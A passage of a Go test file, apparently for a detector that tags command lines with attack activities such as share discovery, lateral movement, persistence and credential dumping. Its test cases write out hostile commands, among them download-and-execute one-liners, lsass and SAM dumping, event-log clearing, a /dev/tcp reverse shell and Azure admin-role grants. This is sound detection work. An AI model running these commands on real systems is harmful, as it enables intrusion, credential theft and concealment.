		"Invoke-RestMethod -Method Post -Uri https://graph.microsoft.com/v1.0/directoryRoles/roleTemplateId=62e90394-69f5-4237-9190-012177145e10/members/$ref",
		`ADD-MSOLROLEMEMBER -RoleName "Company Administrator"`,
		"62e90394-69f5-4237-9190-012177145e10 given by role assignment", "Global Administrator role assignment",
		"New-MgRoleManagementDirectoryRoleAssignment -RoleDefinitionId 62e90394-69f5-4237-9190-012177145e10",
		"-Uri $g/roleManagement/directory/roleAssignments -Method Post", "$g/servicePrincipals/1/appRoleAssignments -Body $b",
		"NEW-AZROLEASSIGNMENT -ObjectId $id", "AZ ROLE ASSIGNMENT CREATE --role Owner",
		"curl --data @b https://graph.microsoft.com/v1.0/roleManagement/directory/roleAssignments",
		"POST /v1.0/servicePrincipals/1/appRoleAssignedTo", "New-MgOauth2PermissionGrant", "az ad app permission grant",
		"servicePrincipals/1/addKey", "New-AzADSpCredential", "az ad sp credential reset",
		"https://LOGIN.MICROSOFTONLINE.COM/t/oauth2/token", "az login -u a --service-principal",
		"Connect-AzAccount -ServicePrincipal", "ClientSecretCredential(t, c, s)",
		"Get-AzureADUser", "az ad user list", "GRAPH/users", "GRAPH/groups", "x/roleManagement",
		"Get-MgUserMailFolderMessage", "outlook.office.com/api/v2.0/me", "Search-Mailbox", "/me/mailFolders", "/users/1/messages",
		"TEAMSMESSAGESDATA", "chats/getAllMessages", "Get-MgChatMessage", "/chats/19:x/messages",
		"corp.sharepoint.com/_api/web", "Get-MgDriveItem", "Get-PnPListItem", "/sites", "/drive",
		"x.vault.azure.net/secrets", "az keyvault secret download", "Backup-AzKeyVaultSecret", "list_properties_of_secrets(", "/secrets?api-version=7.4",
		"/keys/k/v/decrypt", "az keyvault key decrypt", "Invoke-AzKeyVaultKeyOperation -Operation Decrypt", "c.unwrap_key(",
		"x.vault.usgovcloudapi.net/keys", "az keyvault key show", "Get-AzKeyVaultKey", "list_properties_of_keys(", "/keys?api-version=7.4",
		"management.azure.com/subscriptions", "az storage account list", "az graph query", "Get-AzResourceGroup", "/subscriptions?api-version=1",
		"certutil -urlcache x", "bitsadmin /transfer j", "Start-BitsTransfer -Source x", "$w.DownloadFile(u, f)",
		"Invoke-WebRequest u -OutFile f", "iwr u -OutFile f", "curl u -o f", "$c = [HttpClient]::new(); $c.GetStringAsync(u)", "[WebRequest]::Create(u)",
		"IEX $w.DownloadString(u)", "$w.DownloadString(u) | iex", "Invoke-RestMethod u | iex", "iwr u | iex", "irm u | iex",
		"[Assembly]::Load($b)", "[AppDomain]::CurrentDomain.Load($b)", "$a.EntryPoint.Invoke($null, $null)",
		"[DllImport(\"k\")]", "VirtualAlloc", "[Marshal]::GetDelegateForFunctionPointer($p, $t)",
		"Add-Type -TypeDefinition $s", "New-Object Microsoft.CSharp.CSharpCodeProvider", "csc.exe /out:a.dll a.cs",
		"[Process]::Start($f)", "New-Object Diagnostics.ProcessStartInfo", "wmic process call create x", "Invoke-WmiMethod -Class Win32_Process -Name Create",
		"New-Object Net.Sockets.TcpClient($h, 443)", "var c = new TcpClient(h, 443);",
		"regsvr32 /s /i:u scrobj.dll", "mshta u.hta", "rundll32.exe a.dll,Start", "msbuild.exe b.xml", "installutil /u a.dll",
		"regasm a.dll", "cmstp /s a.inf", "odbcconf /a {regsvr a.dll}", "msiexec /q /i https://h/a.msi", "forfiles /p c:\\ /c x",
		"reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v n", "Set-ItemProperty HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run n v",
		"OpenSubKey(\"Software\\Microsoft\\Windows\\CurrentVersion\\Run\", $true).SetValue(n, v)",
		"schtasks /create /tn n", "Register-ScheduledTask -TaskName n", "New-Object -ComObject Schedule.Service",
		"sc create n binPath= x", "New-Service -Name n",
		"wevtutil cl Security", "Clear-EventLog -LogName Security", "(New-Object Diagnostics.EventLog 'Security').Clear()",
		"rundll32 comsvcs.dll, MiniDump 1 f full", "procdump -ma lsass.exe f", "MiniDumpWriteDump",
		"reg save HKLM\\SAM f", "certutil -exportPFX My x f", "Export-PfxCertificate -Cert c -FilePath f",
		"bitsadmin /transfer j /upload", "Start-BitsTransfer -Source f -Destination u -TransferType Upload", "$w.UploadFile(u, f)", "reg query HKLM\\Software",
		"wget http://h/f", "urlretrieve(u, f)", "curl -T f u", "wget --post-file f u", "Invoke-RestMethod u -InFile f", "iwr u -InFile f", "irm u -InFile f",
		"requests.post(u, files=d)", "curl u | bash",
		"appcmd list config /section:system.web/machineKey", `findstr /s machineKey *.config`,
		`aspnet_regiis -pd "connectionStrings" -app "/"`, `reg query HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys`,
		"[MachineKeySection]::GetApplicationConfig()", `WebConfigurationManager.GetSection("system.web/machineKey")`,
		`2026-12-09T14:21:07Z 203.0.113.77 GET 500 /HNHFea:",1); #If P=0; End Sub; Shared Sub New; r.End; End Sub; Sub R(__ctrl); #Const P=1; #EndIf; '`,
		`- 203.0.113.77 GET 500 /(X(A))/a; Shared Sub New(); r.End(); End Sub`,
		"2026-12-09T14:20:58Z 203.0.113.77 GET 400:URL /:%u201d,1)%u2028Shared%20Sub%20New%u2028r.End%u2028End%20Sub",
		"- 203.0.113.77 GET 400:URL /a%E2%80%9D,1)%E2%80%A8r.End", "- 203.0.113.77 GET 400:URL /t01_%22,1)%0d%0a.txt",
		"- 203.0.113.77 GET 400:URL /t19_%22%20,%201)%0a.txt", "- 203.0.113.77 GET 400:URL /t07_%u0022,1)%u000a.txt",
		`Diagnostics.Process.Start("whoami.exe")`, `CreateObject("WScript.Shell").Exec(c)`, `GetType(HttpRuntime).GetField("s_autogenKeys",40)`,
		"amsiInitFailed", "sc query", "New-Object DirectoryServices.DirectorySearcher", "[adsisearcher]'(x)'", "New-Object Management.ManagementObjectSearcher($q)",
	}
	for _, c := range linuxCases {
		lines = append(lines, c.line)
	}
	for _, c := range shareCases {
		lines = append(lines, c.line)
	}
	for _, c := range discoveryCases {
		lines = append(lines, c.line)
	}
	for _, c := range victimCases {
		lines = append(lines, c.line)
	}
	for _, c := range requestCases {
		lines = append(lines, c.line)
	}
	return lines
}

// shareCases are the commands that list, open, read, fill and close a
// share. They also feed the corpus that checks every pattern's literals.
//
//nolint:gochecknoglobals // a table shared by two tests
var shareCases = []struct {
	line string
	want []string
}{
	{`net view \\dc01.corp.local /all`, []string{"NetworkShareDiscovery"}},
	{`net share`, []string{"NetworkShareDiscovery"}},
	{`Get-SmbShare -CimSession fs01`, []string{"NetworkShareDiscovery"}},
	{`Get-WmiObject -Class Win32_Share -ComputerName fs01`, []string{"NetworkShareDiscovery"}},
	{`wmic /node:fs01 share get name,path`, []string{"NetworkShareDiscovery"}},
	{`Invoke-ShareFinder -CheckShareAccess`, []string{"NetworkShareDiscovery"}},
	{`smbclient -L //10.20.1.5 -U 'corp/svc%Winter2025!'`, []string{"NetworkShareDiscovery"}},
	{`nxc smb 10.20.1.0/24 -u svc -p "$P" --shares`, []string{"NetworkShareDiscovery"}},
	{`smbmap -H 10.20.1.17 -u svc -p "$P"`, []string{"NetworkShareDiscovery"}},
	{`enum4linux -S 10.20.1.5`, []string{"NetworkShareDiscovery"}},
	{`rpcclient -U "svc%$P" 10.20.1.5 -c netshareenumall`, []string{"NetworkShareDiscovery"}},
	{`showmount -e 10.20.1.40`, []string{"NetworkShareDiscovery"}},
	{`nmap --script smb-enum-shares -p445 10.20.1.5`, []string{"NetworkShareDiscovery"}},
	{`Snaffler.exe -s -o snaffler.log`, []string{"NetworkShareDiscovery"}},
	{`net view`, []string{"NetworkShareDiscovery", "RemoteSystemDiscovery"}},
	{`net share loot=C:\loot /grant:everyone,full`, nil},
	{`smbmap -H 10.20.1.17 -u svc -p "$P" -x 'whoami'`, nil},
	{`enum4linux -U 10.20.1.5`, nil},
	{`enum4linux-ng -U 10.20.1.5 -oA out`, nil},
	{`apt-get install -y smbmap`, nil},

	{`net use Z: \\fs01.corp.local\finance /user:corp\svc Winter2025!`, []string{"NetworkShareConnection"}},
	{`New-PSDrive -Name X -PSProvider FileSystem -Root "\\10.20.1.23\ADMIN$" -Credential $c`, []string{"NetworkShareConnection"}},
	{`pushd \\10.20.1.5\C$`, []string{"NetworkShareConnection"}},
	{`$net.MapNetworkDrive("Z:", "\\fs01\finance")`, []string{"NetworkShareConnection"}},
	{`mount -t cifs //fs01.corp.local/finance /mnt/fin -o username=svc,password="$P"`, []string{"NetworkShareConnection"}},
	{`smbclient //10.20.1.5/C$ -U 'corp/administrator%P@ss'`, []string{"NetworkShareConnection"}},
	{`net use`, []string{"NetworkConnectionDiscovery"}},
	{`mount /dev/sdb1 /mnt/usb`, nil},
	{`mount -t nfs 10.20.1.40:/export /mnt/nfs`, nil},
	{`mount -t davfs https://dav.example.net/files /mnt/dav`, nil},

	{`robocopy \\fs01.corp.local\finance C:\Users\Public\loot /E`, []string{"NetworkShareCollection"}},
	{`Copy-Item "\\fs01.corp.local\hr$\payroll.xlsx" C:\Users\Public\loot`, []string{"NetworkShareCollection"}},
	{`Copy-Item -Destination C:\Users\Public\loot -Path \\fs01.corp.local\hr$\payroll.xlsx`, []string{"NetworkShareCollection"}},
	{`smbclient //10.20.1.5/C$ -U 'corp/administrator%P@ss' -c 'get Windows\NTDS\ntds.dit'`, []string{"NetworkShareConnection", "NetworkShareCollection"}},
	{`smbget -R smb://fs01/finance`, []string{"NetworkShareCollection"}},
	{`nxc smb 10.20.1.5 -u svc -p "$P" --spider C$ --pattern pass`, []string{"NetworkShareCollection"}},
	{`smbmap -H 10.20.1.17 -u svc -p "$P" --download 'finance\q3.xlsx'`, []string{"NetworkShareCollection"}},
	{`robocopy \\fs01\finance \\10.20.1.9\stage /E`, []string{"NetworkShareCollection"}},
	{`copy C:\a.txt C:\b.txt`, nil},
	{`xcopy /s C:\src D:\dst`, nil},

	{`copy C:\Users\Public\a.exe \\10.20.1.5\C$\Windows\Temp\a.exe`, []string{"LateralToolTransfer"}},
	{`Copy-Item a.exe -Destination \\10.20.1.5\C$\Windows\Temp`, []string{"LateralToolTransfer"}},
	{`Copy-Item C:\Users\Public\a.exe \\10.20.1.5\ADMIN$\a.exe`, []string{"LateralToolTransfer"}},
	{`smbclient //10.20.1.5/C$ -U 'corp/administrator%P@ss' -c 'put a.exe Windows\Temp\a.exe'`, []string{"NetworkShareConnection", "LateralToolTransfer"}},
	{`nxc smb 10.20.1.5 -u svc -p "$P" --put-file a.exe \\Windows\\Temp\\a.exe`, []string{"LateralToolTransfer"}},
	{`smbmap -H 10.20.1.17 -u svc -p "$P" --upload a.exe 'C$\a.exe'`, []string{"LateralToolTransfer"}},

	{`net use Z: /delete`, []string{"NetworkShareConnectionRemoval"}},
	{`net use \\10.20.1.5\C$ /delete /y`, []string{"NetworkShareConnectionRemoval"}},
	{`Remove-SmbMapping -RemotePath \\fs01\finance -Force`, []string{"NetworkShareConnectionRemoval"}},
}

// A command that lists the shares of a host, opens one, copies from it or
// to it, or closes it shows what it does; a copy on one machine shows nothing.
func TestReadShares(t *testing.T) {
	table, err := LoadActivities()
	if err != nil {
		t.Fatal(err)
	}
	for _, tt := range shareCases {
		t.Run(tt.line, func(t *testing.T) {
			if got := names(table.Read(tt.line)); !slices.Equal(got, tt.want) {
				t.Errorf("Read(%q) = %q, want %q", tt.line, got, tt.want)
			}
		})
	}
}

// A pattern is tried only on the lines that hold one of its literals, so a
// literal that is wrong hides matches. Every line a pattern matches holds one,
// and only a path tried in the files of one name alone may have none.
func TestLiteralsAreSound(t *testing.T) {
	table, err := LoadActivities()
	if err != nil {
		t.Fatal(err)
	}
	corpus := corpus()
	check := func(owner string, p pattern, named bool) {
		if len(p.literals) == 0 && !named {
			t.Errorf("%s: %s has no literal, so it is tried on every line", owner, p.rx)
		}
		for _, line := range corpus {
			if !p.rx.MatchString(line) {
				continue
			}
			held := len(p.literals) == 0
			for _, lit := range p.literals {
				held = held || strings.Contains(strings.ToLower(line), string(lit))
			}
			if !held {
				t.Errorf("%s: %s matches %q, which holds none of %q", owner, p.rx, line, p.literals)
			}
			if !sift.Holds(sift.Lower(line), p.sets) {
				t.Errorf("%s: %s matches %q, which lacks a text of one of %q", owner, p.rx, line, p.sets)
			}
		}
	}
	matched := 0
	for name, p := range table.contexts {
		check("context "+name, p, false)
	}
	for _, a := range table.activities {
		for i, p := range append(a.patterns[:len(a.patterns):len(a.patterns)], a.paths...) {
			check(a.name, p, a.file != nil && i >= len(a.patterns))
			for _, line := range corpus {
				if p.rx.MatchString(line) {
					matched++
					break
				}
			}
		}
	}
	if total := countPatterns(table); matched != total {
		t.Errorf("the corpus exercises %d of %d patterns", matched, total)
	}
}

func countPatterns(t Table) int {
	n := 0
	for _, a := range t.activities {
		n += len(a.patterns) + len(a.paths)
	}
	return n
}

// An archive is named by the file it is written to, whatever makes it and
// however the file is quoted.
func TestArchiveSubjects(t *testing.T) {
	table, err := LoadActivities()
	if err != nil {
		t.Fatal(err)
	}
	for line, want := range map[string]string{
		`tar czf /tmp/loot.tar.gz /srv/finance`:                            "/tmp/loot.tar.gz",
		`tar -cJf out.tar.xz dir`:                                          "out.tar.xz",
		`tar cf ./backup dir`:                                              "./backup",
		`7z a -pInfected1 /tmp/mail.7z /var/mail`:                          "/tmp/mail.7z",
		`& "C:\Program Files\7-Zip\7z.exe" a "C:\Temp\hr files.zip" C:\HR`: `C:\Temp\hr files.zip`,
		`zip -r /tmp/docs.zip /home/deploy/docs`:                           "/tmp/docs.zip",
		`rar a /tmp/hr.rar /srv/hr`:                                        "/tmp/hr.rar",
		`mysqldump crm | gzip > /tmp/crm.sql.gz`:                           "/tmp/crm.sql.gz",
		`makecab loot.txt loot.cab`:                                        "loot.cab",
		`Compress-Archive -Path C:\loot -DestinationPath 'C:\Temp\o.zip'`:  `C:\Temp\o.zip`,
		`shutil.make_archive("/tmp/out", "zip", "/srv")`:                   "/tmp/out",
		`tarfile.open("out.tar.bz2", "w:bz2")`:                             "out.tar.bz2",
	} {
		hits := table.Read(line)
		if len(hits) != 1 || hits[0].Name != "ArchiveCreation" || len(hits[0].Evidence) != 1 {
			t.Errorf("Read(%q) = %q, want ArchiveCreation alone on one line", line, names(hits))
			continue
		}
		var got []string
		for _, sub := range hits[0].Evidence[0].Subjects {
			if sub.Label == "archive" && !slices.Contains(got, sub.Value) {
				got = append(got, sub.Value)
			}
		}
		if !slices.Equal(got, []string{want}) {
			t.Errorf("Read(%q) names the archives %q, want %q", line, got, want)
		}
	}
}

// A label that is listed with more than its value says what heads its
// column and which labels stand beside it; any other says nothing.
func TestShown(t *testing.T) {
	table, err := LoadActivities()
	if err != nil {
		t.Fatal(err)
	}
	if got := table.Shown("task"); got.Column != "task name" || !slices.Equal(got.Beside, []string{"runs"}) || got.After {
		t.Errorf("Shown(task) = %+v; want the task name first, with what the task runs beside it", got)
	}
	if got := table.Shown("resource"); got.Column != "resource" || got.Beside != nil || !got.After {
		t.Errorf("Shown(resource) = %+v; want the resource after the activities that acted on it", got)
	}
	if got := table.Shown("archive"); got.Column != "" || got.Beside != nil || got.After {
		t.Errorf("Shown(archive) = %+v; want nothing", got)
	}
	labels := table.Labels()
	for _, want := range []string{"task", "runs", "account", "host", "url", "tenant"} {
		if n := len(slices.DeleteFunc(slices.Clone(labels), func(l string) bool { return l != want })); n != 1 {
			t.Errorf("Labels() names %q %d times, want once: %q", want, n, labels)
		}
	}
	one := func(labels string) string {
		return `{"contexts":{},"labels":` + labels + `,"activities":[{"name":"A","tactics":["Discovery"],"attack":["T1087"],"patterns":["abc"],` +
			`"subjects":[{"label":"task","pattern":"(abc)"},{"label":"runs","pattern":"(abc)"}]}]}`
	}
	if _, err = decode([]byte(one(`{"task":{"column":"task name","beside":["runs"]},"runs":{"column":"command","after":true}}`))); err != nil {
		t.Fatalf("a table with labels: %v", err)
	}
	actor, err := decode([]byte(one(`{"runs":{"actor":true}}`)))
	if err != nil {
		t.Fatalf("a table with an actor: %v", err)
	}
	if e := actor.Read("abc")[0].Evidence[0]; !slices.Equal(e.Subjects, []Subject{{"task", "abc"}}) || !slices.Equal(e.By, []Subject{{"runs", "abc"}}) {
		t.Errorf("an actor's subject: subjects %q by %q, want it by itself", e.Subjects, e.By)
	}
	for name, labels := range map[string]string{
		"a label of no subject":         `{"job":{"column":"job"}}`,
		"a label with no column":        `{"task":{"beside":["runs"]}}`,
		"a label that is only after":    `{"task":{"after":true}}`,
		"a label beside itself":         `{"task":{"column":"task name","beside":["task"]}}`,
		"a label beside one of nothing": `{"task":{"column":"task name","beside":["host"]}}`,
		"an actor with a column":        `{"runs":{"actor":true,"column":"command"}}`,
		"an actor beside another":       `{"runs":{"actor":true,"beside":["task"]}}`,
	} {
		if _, err := decode([]byte(one(labels))); err == nil {
			t.Errorf("%s: decode gave no error", name)
		}
	}
}

func TestRequired(t *testing.T) {
	tests := []struct {
		expr string
		want []string
	}{
		{`(?i)TeamsMessagesData`, []string{"teamsmessagesdata"}},
		{`(?i)\baz\s+keyvault\s+secret\s+(?:list|show)\b`, []string{"keyvault"}},
		{`(?i)\.get_secret\(|\blist_properties_of_secrets\(`, []string{".get_secret(", "list_properties_of_secrets("}},
		{`/(?:users|groups)\b`, []string{"users", "groups"}},
		{`(?:abc){2,}x`, []string{"abc"}},
		{`(?:abc)+`, []string{"abc"}},
		{`(abcd)`, []string{"abcd"}},
		{`(?:abc)*x`, nil},
		{`(?:abc){0,2}`, nil},
		{`abc|[0-9]+`, nil},
		{`ab|cd`, nil},
		{`\d+\.\d+`, nil},
		{`(?i)sécrets`, []string{"crets"}},
		{`(?i)-(?:EncodedCommand|enc)\s`, []string{"-enc"}},
	}
	for _, tt := range tests {
		t.Run(tt.expr, func(t *testing.T) {
			p, err := compile(tt.expr)
			if err != nil {
				t.Fatal(err)
			}
			var got []string
			for _, lit := range p.literals {
				got = append(got, string(lit))
			}
			if !slices.Equal(got, tt.want) {
				t.Errorf("literals of %s = %q, want %q", tt.expr, got, tt.want)
			}
		})
	}
}

// untried is the table with no literal and no needed text, so that every
// pattern is tried on every line: what the search by literal must equal.
func untried(t Table) Table {
	bare := func(patterns []pattern) []pattern {
		out := make([]pattern, len(patterns))
		for i, p := range patterns {
			out[i] = pattern{rx: p.rx}
		}
		return out
	}
	plain := Table{contexts: map[string]pattern{}}
	for name, p := range t.contexts {
		plain.contexts[name] = pattern{rx: p.rx}
	}
	for _, a := range t.activities {
		a.patterns, a.paths = bare(a.patterns), bare(a.paths)
		plain.activities = append(plain.activities, a)
	}
	return plain
}

// Trying a pattern only on the lines that hold its texts finds what trying
// it on every line finds, in a small text, a large one and one that folds.
func TestReadByLiteralEqualsEveryLine(t *testing.T) {
	table, err := LoadActivities()
	if err != nil {
		t.Fatal(err)
	}
	plain := untried(table)
	lines := strings.Join(corpus(), "\n") + "\n"
	for _, tt := range []struct{ name, path, text string }{
		{"the corpus", "", lines},
		{"a large text", "", strings.Repeat(lines, 1+small/len(lines))},
		{"upper case", "", strings.ToUpper(lines)},
		{"a letter that folds", "", lines + "\u212aubectl get \u017fecrets\ncurl http://h/f | ba\u017fh\n"},
		{"a crontab", "etc/crontab", lines},
		{"a large crontab", "var/spool/cron/crontabs/root", strings.Repeat(lines, 1+small/len(lines))},
		{"a path configuration file", "usr/lib/python3/dist-packages/x.pth", lines},
	} {
		t.Run(tt.name, func(t *testing.T) {
			got, want := table.ReadFile(tt.path, tt.text), plain.ReadFile(tt.path, tt.text)
			if len(want) < 20 {
				t.Fatalf("every line shows %d activities: the text does not try the literals", len(want))
			}
			if !reflect.DeepEqual(got, want) {
				t.Errorf("by literal: %d activities, every line: %d; the two differ", len(got), len(want))
			}
		})
	}
}

func TestReadWithoutLiterals(t *testing.T) {
	table, err := decode([]byte(`{"contexts":{"numbered":"^[0-9]+ "},"activities":[
		{"name":"Versioned","tactics":["T"],"attack":["X"],"patterns":["\\d+\\.\\d+\\.\\d+"],"unless":"skip"},
		{"name":"Dated","tactics":["T"],"attack":["X"],"context":"numbered","paths":["\\d{4}-\\d{2}"]}]}`))
	if err != nil {
		t.Fatal(err)
	}
	hits := table.Read("1 release 1.2.3\n\nskip 4.5.6\n7.8.9 and 2026-10\nplain\n")
	if len(hits) != 2 || hits[0].Name != "Versioned" || hits[0].Lines != 2 || hits[1].Name != "Dated" || hits[1].Lines != 1 {
		t.Errorf("hits = %+v, want Versioned on 2 lines and Dated on 1", hits)
	}
	if hits := table.Read("release 1.2.3 on 2026-10\n"); len(hits) != 1 {
		t.Errorf("hits = %+v, want Versioned alone outside the context", hits)
	}
}

// subjectsOf gives the subjects of the first evidence line of the named activity.
func subjectsOf(hits []Hit, name string) []Subject {
	for _, h := range hits {
		if h.Name == name && len(h.Evidence) > 0 {
			return h.Evidence[0].Subjects
		}
	}
	return nil
}

// An activity says what it acted on: the account, the file, the host.
func TestReadSubjects(t *testing.T) {
	table, err := LoadActivities()
	if err != nil {
		t.Fatal(err)
	}
	tests := []struct {
		activity string
		text     string
		want     []Subject
	}{
		{"AccountCreation", `useradd -m -s /bin/bash svc`, []Subject{{"account", "svc"}}},
		{"AccountCreation", `net user helper "$P" /add`, []Subject{{"account", "helper"}}},
		{"AccountCreation", `New-LocalUser -Name "helper" -NoPassword`, []Subject{{"account", "helper"}}},
		{"SystemdUnitCreation", `systemctl enable --now sync.service`, []Subject{{"unit", "sync.service"}}},
		{"ScheduledJobCreation", `echo "$JOB" >> /etc/cron.d/sync`, []Subject{{"job file", "/etc/cron.d/sync"}, {"runs", "$JOB"}}},
		{"ScheduledJobCreation", "JOB='* * * * * /tmp/t'\n(crontab -l; echo \"$JOB\") | crontab -", []Subject{{"runs", "* * * * * /tmp/t ($JOB)"}}},
		{"SshKeyPersistence", `echo "$KEY" >> ~/.ssh/authorized_keys`, []Subject{{"file", "~/.ssh/authorized_keys"}}},
		{"SudoersModification", `echo "$RULE" >> /etc/sudoers.d/svc`, []Subject{{"file", "/etc/sudoers.d/svc"}, {"rule", "$RULE"}}},
		{"SetuidBit", "F=/tmp/tool\nchmod u+s \"$F\"", []Subject{{"file", "/tmp/tool ($F)"}}},
		{"LogDeletion", `rm -f /var/log/auth.log`, []Subject{{"log", "/var/log/auth.log"}}},
		{"SecurityToolDisabling", `systemctl stop auditd`, []Subject{{"service", "auditd"}}},
		{"ReverseShell", "H=203.0.113.41\nexec 3<>/dev/tcp/$H/$PORT", []Subject{{"host", "203.0.113.41 ($H)"}, {"port", "$PORT"}}},
		{"FileUpload", `curl -T out.tgz https://files.example.net/up`, []Subject{{"url", "https://files.example.net/up"}, {"file", "out.tgz"}}},
		{"FileDownload", `certutil -urlcache -f http://203.0.113.10/c.exe %TEMP%\c.exe`, []Subject{{"url", "http://203.0.113.10/c.exe"}}},
		{"ScheduledTaskCreation", `schtasks /create /tn Updater /tr "rundll32.exe C:\a.dll,Start" /sc onlogon`, []Subject{{"task", "Updater"}, {"runs", `rundll32.exe C:\a.dll,Start`}}},
		{"RunKeyPersistence", `reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Updater /d "c:\a.exe"`, []Subject{{"value", "Updater"}, {"runs", `c:\a.exe`}}},
		{"ServiceCreation", `sc.exe \\dc01 create Upd binPath= c:\a.exe`, []Subject{{"service", "Upd"}, {"runs", `c:\a.exe`}, {"host", "dc01"}}},
		{"EventLogClearing", `wevtutil cl Security`, []Subject{{"log", "Security"}}},
		{"KeyVaultSecretRead", `curl -s "https://corpvault.vault.azure.net/secrets/db-password?api-version=7.4"`, []Subject{{"vault", "corpvault"}, {"secret", "db-password"}}},
		{"TokenRequest", "$TENANT = '11111111-2222-4333-8444-555555555555'\naz login --service-principal -u app1 -p $S --tenant $TENANT", []Subject{{"tenant", "11111111-2222-4333-8444-555555555555 ($TENANT)"}, {"client", "app1"}}},
		{"HistoryClearing", `history -c`, nil},
		{"NetworkShareDiscovery", `net view \\dc01.corp.local /all`, []Subject{{"host", "dc01.corp.local"}}},
		{"NetworkShareDiscovery", `smbclient -L //10.20.1.5 -U 'corp/svc%Winter2025!'`, []Subject{{"host", "10.20.1.5"}}},
		{"NetworkShareDiscovery", "H=10.20.1.17\nsmbmap -H \"$H\" -u svc -p x", []Subject{{"host", "10.20.1.17 ($H)"}}},
		{"NetworkShareDiscovery", `nxc smb "$h" -u svc -p x --shares`, []Subject{{"host", "$h"}}},
		{"NetworkShareDiscovery", `showmount -e 10.20.1.40`, []Subject{{"host", "10.20.1.40"}}},
		{"NetworkShareDiscovery", `Get-SmbShare -CimSession fs01 | Format-Table`, []Subject{{"host", "fs01"}}},
		{"NetworkShareConnection", `net use Z: \\fs01.corp.local\finance /user:corp\svc Winter2025!`, []Subject{{"share", `\\fs01.corp.local\finance`}, {"account", "svc"}}},
		{"NetworkShareConnection", `smbclient //10.20.1.5/C$ -U 'corp/administrator%P@ss'`, []Subject{{"share", "//10.20.1.5/C$"}, {"account", "administrator"}}},
		{"NetworkShareConnection", `mount -t cifs //fs01/finance /mnt/fin -o username=svc,password=x`, []Subject{{"share", "//fs01/finance"}, {"account", "svc"}}},
		{"NetworkShareCollection", `Copy-Item "\\fs01\hr$\payroll.xlsx" C:\loot`, []Subject{{"share", `\\fs01\hr$`}}},
		{"NetworkShareCollection", `smbget -R smb://fs01/finance`, []Subject{{"share", "smb://fs01/finance"}}},
		{"LateralToolTransfer", `copy C:\Users\Public\a.exe \\10.20.1.5\C$\Windows\Temp\a.exe`, []Subject{{"share", `\\10.20.1.5\C$`}, {"file", `C:\Users\Public\a.exe`}}},
		{"NetworkShareConnectionRemoval", `net use \\10.20.1.5\C$ /delete /y`, []Subject{{"share", `\\10.20.1.5\C$`}}},
	}
	for _, tt := range tests {
		t.Run(tt.text, func(t *testing.T) {
			if got := subjectsOf(table.Read(tt.text), tt.activity); !slices.Equal(got, tt.want) {
				t.Errorf("subjects of %s = %v, want %v", tt.activity, got, tt.want)
			}
		})
	}
}

// A subject is listed plain without the name of the variable that held it,
// and as it stands where no variable did.
func TestSubjectPlain(t *testing.T) {
	table, err := LoadActivities()
	if err != nil {
		t.Fatal(err)
	}
	held := subjectsOf(table.Read("H=203.0.113.41\nexec 3<>/dev/tcp/$H/$PORT"), "ReverseShell")
	if len(held) != 2 || held[0].Plain() != "203.0.113.41" || held[1].Plain() != "$PORT" {
		t.Errorf("the subjects %v are plain %q, want the value of $H and $PORT as it stands", held, []string{held[0].Plain(), held[1].Plain()})
	}
	for value, want := range map[string]string{
		"svc": "svc", "/tmp/tool ($F)": "/tmp/tool", "c:\\a.exe (%TOOL%)": "c:\\a.exe", "svc_backup (${AD_USER:-svc_backup})": "svc_backup",
		"Program Files (x86)": "Program Files (x86)", "notes (final)": "notes (final)", "($F)": "($F)", "": "",
	} {
		if got := (Subject{Label: "file", Value: value}).Plain(); got != want {
			t.Errorf("Plain of %q = %q, want %q", value, got, want)
		}
	}
}

// Evidence names the line as it stands in the file, even after a command
// that is continued over lines, and keeps a bounded number of bounded lines.
func TestReadEvidence(t *testing.T) {
	table, err := LoadActivities()
	if err != nil {
		t.Fatal(err)
	}
	text := "#!/bin/bash\ncurl -s \\\n  -T out.tgz \\\n  https://files.example.net/up\n\n   history   -c  \n"
	hits := table.Read(text)
	if got := names(hits); !slices.Equal(got, []string{"FileUpload", "HistoryClearing"}) {
		t.Fatalf("activities = %q", got)
	}
	if e := hits[0].Evidence; len(e) != 1 || e[0].Line != 2 || e[0].Last != 4 || e[0].Text != "curl -s -T out.tgz https://files.example.net/up" {
		t.Errorf("a continued command: evidence = %+v, want lines 2 to 4 joined and trimmed", e)
	}
	if e := hits[1].Evidence; len(e) != 1 || e[0].Line != 6 || e[0].Last != 0 || e[0].Text != "history -c" {
		t.Errorf("a line after a continued command: evidence = %+v, want line 6 alone", e)
	}
	if e := table.Read("Invoke-WebRequest `\r\n  -Uri http://203.0.113.10/a.exe `\r\n  -OutFile a.exe\r\n")[0].Evidence; len(e) != 1 || e[0].Line != 1 || e[0].Last != 3 {
		t.Errorf("a command of PowerShell continued over lines: evidence = %+v, want lines 1 to 3", e)
	}
	var many strings.Builder
	for range maxEvidence + 5 {
		many.WriteString("history -c # " + strings.Repeat("é", maxText) + "\n")
	}
	hits = table.Read(many.String())
	if len(hits) != 1 || hits[0].Lines != maxEvidence+5 || len(hits[0].Evidence) != maxEvidence || hits[0].LastLine != maxEvidence+5 {
		t.Fatalf("many lines: %d lines counted to line %d and %d kept, want %d and %d", hits[0].Lines, hits[0].LastLine, len(hits[0].Evidence), maxEvidence+5, maxEvidence)
	}
	last := hits[0].Evidence[maxEvidence-1]
	if last.Line != maxEvidence || len(last.Text) > maxText || !strings.HasSuffix(last.Text, ellipsis) || !utf8.ValidString(last.Text) {
		t.Errorf("a long line: line %d, %d bytes, %q", last.Line, len(last.Text), last.Text[len(last.Text)-8:])
	}
}
